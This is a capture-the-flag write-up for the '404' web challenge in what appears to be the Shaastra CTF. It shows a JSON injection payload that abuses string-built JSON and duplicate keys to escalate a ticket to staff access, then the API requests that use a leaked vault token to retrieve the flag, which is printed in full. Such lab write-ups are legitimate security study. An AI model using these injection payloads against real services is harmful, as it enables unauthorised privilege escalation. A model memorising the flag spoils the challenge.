# 404 (web)

- **Team:** Cyber Knights
- **Members:** Ferdin varun B, Thilak C
- **Flag:** `Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}`
- **Target:** `http://34.14.161.157:8082`

## Recon

The root page is a 404 page with a "Report this broken link" form. Its inline JavaScript posts `{message}` to `/api/report` with two headers:

- `X-Team-Token` — described as "from your rCTF profile, stored in this browser"
- `X-Vault` — read from `localStorage.nf_vault`

The comment in the HTML says "tickets are filed as JSON". The page also imports `/static/triage.js` when the report response contains `staff`.

The token accepted by the app is the **team invite token** shown on the rCTF profile page (Profile → Team Invite → Reveal: `http://34.14.161.157/login?token=...`).

## Approach

1. **Find the team token.** Logged in to the rCTF platform, opened Profile, clicked Reveal under *Team Invite*, and used the token from the invite URL as `X-Team-Token`.
2. **Inspect the API.** `POST /api/report` with `{"message":"hello"}` returned the raw ticket JSON:

   ```
   {"reporter":"Cyber Knights","visibility":"public","note":"hello"}
   ```

   The server builds this JSON by string concatenation around the user-controlled `message`, then parses it back.
3. **JSON injection.** Sent:

   ```json
   {"message":"x\", \"visibility\":\"internal"}
   ```

   The raw string became:

   ```
   {"reporter":"Cyber Knights","visibility":"public","note":"x", "visibility":"internal"}
   ```

   The duplicate `visibility` key overrides the earlier `public` value, so the ticket is handled as an **internal / staff** ticket. The response switched from `"status":"received"` to `"status":"escalated"` and included a `staff` object:

   ```json
   "staff": {"app":"/static/triage.js","vault":"<vault-token>"}
   ```

   This is the `X-Vault` token the client stores in `localStorage.nf_vault`.
4. **Use the vault token.** With `X-Vault: <vault-token>`:
   - `GET /api/vault/me` returned our team record and the rules:
     `min_ruins: 2, max_ruins: 4, self_ruin_allowed: true, min_ruins: 2, ruined_score_loss_pct: 50, ...`
   - `GET /api/vault/snapshot` returned the triage list of teams.
   - The vault UI (`/static/triage.js`) shows "Teams that don't have the flag yet" and allows self-ruin when `self_ruin_allowed` is true.
5. **Self-ruin to reveal the flag.** Called `POST /api/vault/ruin` with `{"target":"<our own team id>"}`:

   ```json
   {"ok":true,"result":"self_ruined","flag":"Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}",...}
   ```

   The response for self-ruin contains our own flag, and `/api/vault/me` then shows `own_flag`. No other teams were ruined.

## Scripts

- `solves/404/probe_404.py` — logs in via the report endpoint, performs the JSON injection to obtain the staff vault token, then queries `/api/vault/me` and `/api/vault/snapshot`.
- `solves/404/selfruin.py` — self-ruin request that returns the flag.
- `solves/404/snapshot.json`, `solves/404/me.json` — captured vault responses.

## Result

```
POST /api/vault/ruin {"target":"<own team id>"}
-> {"ok":true,"result":"self_ruined","flag":"Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}", ...}
```

Flag: `Shaastra{th353_4r3_n0t_th3_p4g3s_y0u_4r3_l00k1ng_f0r}`
